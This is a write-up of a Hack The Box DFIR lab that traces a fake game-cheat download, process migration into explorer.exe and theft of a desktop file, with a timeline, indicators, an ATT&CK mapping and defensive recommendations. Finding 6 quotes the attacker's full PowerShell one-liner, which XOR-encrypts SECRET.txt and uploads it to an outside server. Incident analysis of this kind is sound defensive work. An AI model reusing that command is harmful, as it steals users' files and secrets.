# CincoDeTiburon: network traffic investigation

| | |
|---|---|
| **Source** | Hack The Box Sherlock (active as of 2026-12-28) |
| **Difficulty** | Very Easy |
| **Category** | DFIR |
| **Evidence** | Packet capture (PCAP) |
| **Tools** | Wireshark, CyberChef |
| **Completed** | 2026-12-28 (all 11 tasks) |

## Executive summary

On 2026-12-07, the user `Blue` downloaded and ran `RobRunAimBot.exe`, a malicious program presented as a game cheat. It connected to an attacker-controlled machine on the local network (`10.0.0[.]6`), and the attacker's activity later moved into `explorer.exe`, a trusted Windows process. About four and a half minutes after the download, a PowerShell command read `SECRET.txt` from the user's desktop, encrypted a copy with XOR and sent it to an external server (`209.94.62[.]96`). The file was recovered and contained a password, which should be treated as compromised.

## Scenario

A parent asked for help after installing what she believed was monitoring software, "Wireshark 5.0", on her son's computer and collecting a packet capture. The task is to examine the capture and establish what happened.

## Timeline

All times are in UTC.

| Time | Event | Evidence |
|---|---|---|
| 2026-12-07 02:02:39 | `RobRunAimBot.exe` downloaded from `www[.]w3ch43t3rz[.]com` | PCAP, packet 23094 |
| 2026-12-07 02:02:40 | `RobRunAimBot.exe` (PID 11164) started by `firefox.exe` (PID 8368) | PCAP process information |
| 2026-12-07 02:02:52 | `RobRunAimBot.exe` connects to `10.0.0[.]6:9876` | PCAP, packet 23421 |
| 2026-12-07 02:06:19 | `explorer.exe` (PID 4680) begins communicating with `10.0.0[.]6` | PCAP process information |
| 2026-12-07 02:07:02 | `powershell.exe` (PID 4860) started with the upload command | PCAP process information |
| 2026-12-07 02:07:16 | `POST /stash` to `209.94.62[.]96:4321` | PCAP, packet 73663 |

## Findings

### 1. A program was downloaded from a suspicious website

Wireshark's HTTP object list shows the victim's traffic included `RobRunAimBot.exe` (7,680 bytes, content type `application/x-msdos-program`), served by `www[.]w3ch43t3rz[.]com` on port 1234 (packet 23094). A Windows program delivered over unencrypted HTTP on a non-standard port is a strong warning sign.

Evidence: <img width="451" height="130" alt="task1-http-objects" src="https://github.com/user-attachments/assets/8200f9f3-e5de-4f12-9cd7-dd04d8d1845c" />

### 2. The downloaded program connected to another machine

The victim (`10.0.0.34`) opened a connection to `10.0.0.6` on port 9876 (packet 23421), about 13 seconds after the download. The capture's process information shows that `RobRunAimBot.exe`, run from the user's Downloads folder, made this connection. The destination is a private address, so it is on the local network.

Evidence: <img width="928" height="399" alt="task3-connection" src="https://github.com/user-attachments/assets/0424bcac-3b2c-4660-89df-7dc8e1f918b0" />

### 3. The user's browser launched the program

`RobRunAimBot.exe` (PID 11164) started at 2026-12-07 02:02:40 UTC under the user account `Blue`. Its parent was `firefox.exe` (PID 8368), which is consistent with the user opening the file from the browser's downloads.

Evidence: <img width="928" height="399" alt="task3-connection" src="https://github.com/user-attachments/assets/5f0d1846-f772-4335-92fa-0c05603dafa3" />

<img width="469" height="408" alt="task6-parent-process" src="https://github.com/user-attachments/assets/e63afc7e-47ca-4aaa-9db5-c47ae086d46f" />

### 4. The attacker moved into a trusted Windows process

From about 02:06:19 UTC, traffic to the attacker's machine (`10.0.0.6`) came from `explorer.exe` (PID 4680), the normal Windows desktop process, and was encrypted with TLS 1.2. This indicates the attacker migrated out of `RobRunAimBot.exe` into a legitimate process to blend in and keep access.

Evidence: <img width="855" height="403" alt="task7-migration" src="https://github.com/user-attachments/assets/bce01205-57d0-4f46-9f97-157dc4c7580f" />

### 5. Data was sent out to an external server

At 02:07:16 UTC the victim (`10.0.0.34`) sent an HTTP `POST /stash` request to `209.94.62[.]96` on port 4321 (packet 73663). Unlike the earlier traffic to `10.0.0.6`, this destination is a public address. It is the same server that delivered `RobRunAimBot.exe`, on a different port. The request body is not readable as plain text.

Evidence: <img width="895" height="400" alt="task8-exfil-post" src="https://github.com/user-attachments/assets/eba09746-01f3-41fe-bb1c-3bcae83f88cd" />

### 6. PowerShell sent the file

The capture's process information shows `powershell.exe` made the upload connection, using this command. It reads `C:\Users\Blue\Desktop\SECRET.txt`, encrypts the copy in memory and uploads it. The original file is not changed. The capture does not identify the process that started PowerShell (parent PID 7868), so the link to the attacker's session is inferred from the timing and the shared server.

```
powershell -Command $k=[Text.Encoding]::ASCII.GetBytes('H3sN0tC0mingH0m3'); $d=[IO.File]::ReadAllBytes('C:\Users\Blue\Desktop\SECRET.txt'); for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i] -bxor $k[$i % $k.Length]}; (New-Object Net.WebClient).UploadData('http://209.94.62.96:4321/stash','POST',$d)
```

Evidence: process information on the first packet of the upload connection (packet 73646)

### 7. The stolen file was decrypted

The script scrambled the file with a repeating-key XOR before sending it, using the key `H3sN0tC0mingH0m3`. Because XOR is reversible, the 851-byte request body was copied from packet 73663 as hex and decrypted in CyberChef (From Hex, then XOR with the key as UTF8). The result is readable text: a personal note that admits to game cheating and contains an installer password, `MomStillThinksImGood123`.

Evidence: <img width="757" height="396" alt="task11-cyberchef-decrypt" src="https://github.com/user-attachments/assets/7180c1e2-443b-44c2-bfad-f44a022a8f69" />

## Indicators of compromise

| Type | Value | Context |
|---|---|---|
| Domain | `www[.]w3ch43t3rz[.]com` | Served the downloaded program (port 1234) |
| File name | `RobRunAimBot.exe` | Downloaded program, 7,680 bytes |
| IP and port | `10.0.0[.]6:9876` | Connection made by the downloaded program |
| IP and port | `209.94.62[.]96:4321` | Destination of the exfiltrated data |
| URL path | `/stash` | Upload path |
| XOR key | `H3sN0tC0mingH0m3` | Used to scramble the file before upload |
| File path | `C:\Users\Blue\Desktop\SECRET.txt` | File that was exfiltrated |

## MITRE ATT&CK mapping

| Tactic | Technique | ID | Evidence |
|---|---|---|---|
| Execution | User Execution: Malicious File | T1204.002 | User ran `RobRunAimBot.exe` |
| Execution | Command and Scripting Interpreter: PowerShell | T1059.001 | Upload command |
| Exfiltration | Exfiltration Over Unencrypted Non-C2 Protocol | T1048.003 | HTTP `POST` to a separate server |
| Defense Evasion, Privilege Escalation | Process Injection | T1055 | Attacker traffic moved from `RobRunAimBot.exe` to `explorer.exe` |

## Recommendations

**Contain and recover**

- Disconnect the victim machine from the network, then rebuild it from a trusted source. Removing `RobRunAimBot.exe` alone is not enough, because the attacker had moved into another process.
- Change the exposed password anywhere it is used, from a clean device.
- Isolate and investigate `10.0.0[.]6`, which is on the same local network.
- Block `209.94.62[.]96` and `www[.]w3ch43t3rz[.]com`.

**Prevent it**

- Allow only approved programs to run, and block programs launched from the Downloads folder.
- Use a standard account for daily work and require an administrator to approve new software.
- Restrict outbound traffic to the ports that are needed. Ports 1234 and 4321 were both used here.
- Store passwords in a password manager, not in text files.

**Detect it next time**

Endpoint detection and response (EDR) is the best fit, because it records process activity on the machine itself. Useful alerts:

- An unknown program launched by a browser from the Downloads folder.
- Code injected into `explorer.exe`, or `explorer.exe` making unusual network connections.
- PowerShell that reads a file and uploads it. PowerShell script block logging (event ID 4104) also records the command.
- HTTP uploads to a bare IP address on an unusual port.

## What I learned

This lab taught me how to investigate an incident in Wireshark:

- Using the HTTP object list to find a suspicious download.
- Filtering by address and process to separate attacker traffic from normal activity.
- Checking the rest of a conversation when one packet does not show enough. The upload packet had no process details, but the first packet of the same connection identified PowerShell and its full command.
